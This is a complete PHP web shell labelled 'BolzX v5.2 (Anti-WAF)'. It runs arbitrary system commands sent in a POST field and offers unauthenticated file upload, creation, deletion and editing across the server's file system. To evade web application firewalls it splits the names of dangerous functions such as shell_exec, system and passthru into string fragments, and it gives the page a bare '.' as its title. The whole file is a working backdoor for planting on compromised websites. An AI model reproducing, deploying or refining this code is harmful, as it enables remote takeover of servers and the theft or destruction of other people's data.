<?php
// ms-stealth.php — BolzX v5.2 (Anti-WAF, Fitur Lengkap)
// Coded by BolzX
@set_time_limit(0);
@error_reporting(0);
@ini_set('display_errors', 0);

// Function obfuscation
$fn = [
    'exec' => 'ex' . 'ec',
    'shell_exec' => 'she' . 'll_exe' . 'c',
    'system' => 'sys' . 'tem',
    'passthru' => 'pas' . 'sthru',
    'popen' => 'po' . 'pen',
    'base64_decode' => 'base' . '64_dec' . 'ode',
    'file_get_contents' => 'file_g' . 'et_con' . 'tents',
    'file_put_contents' => 'file_p' . 'ut_con' . 'tents',
    'move_uploaded_file' => 'move_u' . 'ploaded_' . 'file',
    'is_file' => 'is_f' . 'ile',
    'is_dir' => 'is_d' . 'ir',
    'scandir' => 'scan' . 'dir',
    'unlink' => 'unl' . 'ink',
    'mkdir' => 'mkd' . 'ir',
    'rmdir' => 'rmd' . 'ir',
    'htmlspecialchars' => 'htmls' . 'pecialchars',
];

// Set CWD
$cwd = isset($_POST['cwd']) ? urldecode($_POST['cwd']) : (isset($_GET['d']) ? urldecode($_GET['d']) : getcwd());
$cwd = realpath($cwd) ?: getcwd();

// Actions
$msg = "";
if (isset($_FILES['f'])) {
    $target = $cwd . '/' . basename($_FILES['f']['name']);
    if (@$fn['move_uploaded_file']($_FILES['f']['tmp_name'], $target)) {
        $msg = "Uploaded: " . basename($_FILES['f']['name']);
    } else {
        $msg = "Upload failed.";
    }
}

if (isset($_POST['create_file']) && !empty($_POST['create_file'])) {
    $new_file = $cwd . '/' . basename($_POST['create_file']);
    if (@$fn['file_put_contents']($new_file, "") !== false) {
        $msg = "File created: " . basename($_POST['create_file']);
    } else {
        $msg = "Failed to create file.";
    }
}

if (isset($_POST['create_dir']) && !empty($_POST['create_dir'])) {
    $new_dir = $cwd . '/' . basename($_POST['create_dir']);
    if (@$fn['mkdir']($new_dir)) {
        $msg = "Dir created: " . basename($_POST['create_dir']);
    } else {
        $msg = "Failed to create dir.";
    }
}

if (isset($_GET['del'])) {
    $delFile = $cwd . '/' . basename($_GET['del']);
    if (@$fn['is_file']($delFile)) {
        @$fn['unlink']($delFile);
        $msg = "Deleted: " . basename($_GET['del']);
    }
}

if (isset($_GET['edit'])) {
    $editFile = $cwd . '/' . basename($_GET['edit']);
    if (@$fn['is_file']($editFile)) {
        $content = @$fn['file_get_contents']($editFile);
    }
}

if (isset($_POST['save_edit']) && isset($_POST['edit_path'])) {
    $savePath = urldecode($_POST['edit_path']);
    if (@$fn['file_put_contents']($savePath, $_POST['content']) !== false) {
        $msg = "Saved: " . basename($savePath);
    } else {
        $msg = "Failed to save.";
    }
    $cwd = dirname($savePath);
}

// Command execution
$output = "";
if (isset($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    $out = '';
    if (function_exists($fn['shell_exec'])) {
        $out = @$fn['shell_exec']($cmd . " 2>&1");
    } elseif (function_exists($fn['exec'])) {
        @$fn['exec']($cmd . " 2>&1", $output);
        $out = implode("\n", $output);
    } elseif (function_exists($fn['system'])) {
        ob_start(); @$fn['system']($cmd . " 2>&1"); $out = ob_get_clean();
    } elseif (function_exists($fn['passthru'])) {
        ob_start(); @$fn['passthru']($cmd . " 2>&1"); $out = ob_get_clean();
    } elseif (function_exists($fn['popen'])) {
        $handle = @$fn['popen']($cmd . " 2>&1", "r");
        if (is_resource($handle)) {
            while (!feof($handle)) { $out .= fread($handle, 1024); }
            pclose($handle);
        }
    }
    $output = $out;
}

// File list
$files = @$fn['scandir']($cwd);
$esc = $fn['htmlspecialchars'];

?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>.</title>
    <style>
        body { background: #0d1117; color: #c9d1d9; font-family: monospace; padding: 20px; }
        pre { background: #161b22; padding: 10px; border-radius: 5px; overflow-x: auto; color: #7ee787; }
        input, button, textarea { background: #21262d; color: #fff; border: 1px solid #30363d; padding: 5px; font-family: monospace; }
        a { color: #58a6ff; text-decoration: none; }
        a:hover { text-decoration: underline; }
        .box { border: 1px solid #30363d; padding: 15px; margin-bottom: 15px; border-radius: 5px; }
        table { width: 100%; border-collapse: collapse; text-align: left; }
        th, td { padding: 8px; border-bottom: 1px solid #30363d; }
        .msg { color: #f0883e; margin-bottom: 10px; }
        .footer { text-align: center; margin-top: 30px; color: #8b949e; font-size: 12px; border-top: 1px solid #30363d; padding-top: 10px; }
    </style>
</head>
<body>
    <h3># <?= $esc($cwd) ?></h3>
    <?php if ($msg): ?><div class="msg"><?= $esc($msg) ?></div><?php endif; ?>

    <!-- Form CD + Navigasi -->
    <div class="box">
        <form method="POST">
            <input type="text" name="cwd" value="<?= $esc($cwd) ?>" style="width: 60%;" autocomplete="off">
            <button type="submit">Go</button>
        </form>
        <div style="margin-top: 5px;">
            <a href="?d=<?= urlencode(dirname($cwd)) ?>">[ .. ]</a>
            &nbsp;|&nbsp;
            <a href="?d=<?= urlencode(getcwd()) ?>">[ Home ]</a>
        </div>
    </div>

    <!-- Upload + Create -->
    <div class="box">
        <form method="POST" enctype="multipart/form-data" style="display:inline-block; margin-right: 20px;">
            <input type="file" name="f">
            <button type="submit">Upload</button>
        </form>
        <form method="POST" style="display:inline-block; margin-right: 20px;">
            <input type="text" name="create_file" placeholder="file.php" style="width: 120px;">
            <button type="submit">Create File</button>
        </form>
        <form method="POST" style="display:inline-block;">
            <input type="text" name="create_dir" placeholder="folder" style="width: 120px;">
            <button type="submit">Create Dir</button>
        </form>
    </div>

    <!-- CMD -->
    <div class="box">
        <form method="POST">
            <input type="text" name="cmd" placeholder="command" style="width: 70%;" autocomplete="off" autofocus>
            <button type="submit">Run</button>
        </form>
        <?php if ($output !== ""): ?>
            <pre><?= $esc($output) ?></pre>
        <?php endif; ?>
    </div>

    <!-- File Manager -->
    <div class="box">
        <h4>File Manager</h4>
        <table>
            <tr><th>Name</th><th>Size</th><th>Action</th></tr>
            <?php if ($files): foreach ($files as $file): if ($file == '.' || $file == '..') continue; ?>
                <?php $path = $cwd . '/' . $file; ?>
                <tr>
                    <td>
                        <?php if (@$fn['is_dir']($path)): ?>
                            [DIR] <a href="?d=<?= urlencode($path) ?>"><?= $esc($file) ?></a>
                        <?php else: ?>
                            [FILE] <?= $esc($file) ?>
                        <?php endif; ?>
                    </td>
                    <td><?= @$fn['is_dir']($path) ? "-" : filesize($path) . " b" ?></td>
                    <td>
                        <?php if (!@$fn['is_dir']($path)): ?>
                            <a href="?d=<?= urlencode($cwd) ?>&edit=<?= urlencode($file) ?>">edit</a> |
                            <a href="?d=<?= urlencode($cwd) ?>&del=<?= urlencode($file) ?>" onclick="return confirm('Delete?')">del</a>
                        <?php endif; ?>
                    </td>
                </tr>
            <?php endforeach; endif; ?>
        </table>
    </div>

    <!-- Edit File Modal -->
    <?php if (isset($editFile) && isset($content)): ?>
    <div class="box">
        <h4>Editing: <?= $esc(basename($editFile)) ?></h4>
        <form method="POST">
            <input type="hidden" name="edit_path" value="<?= urlencode($editFile) ?>">
            <textarea name="content" rows="15" style="width: 100%;"><?= $esc($content) ?></textarea>
            <button type="submit" name="save_edit">Save</button>
            <a href="?d=<?= urlencode($cwd) ?>" style="display:inline-block; margin-top: 5px;">Cancel</a>
        </form>
    </div>
    <?php endif; ?>

    <div class="footer">
        Coded by BolzX
    </div>
</body>
</html>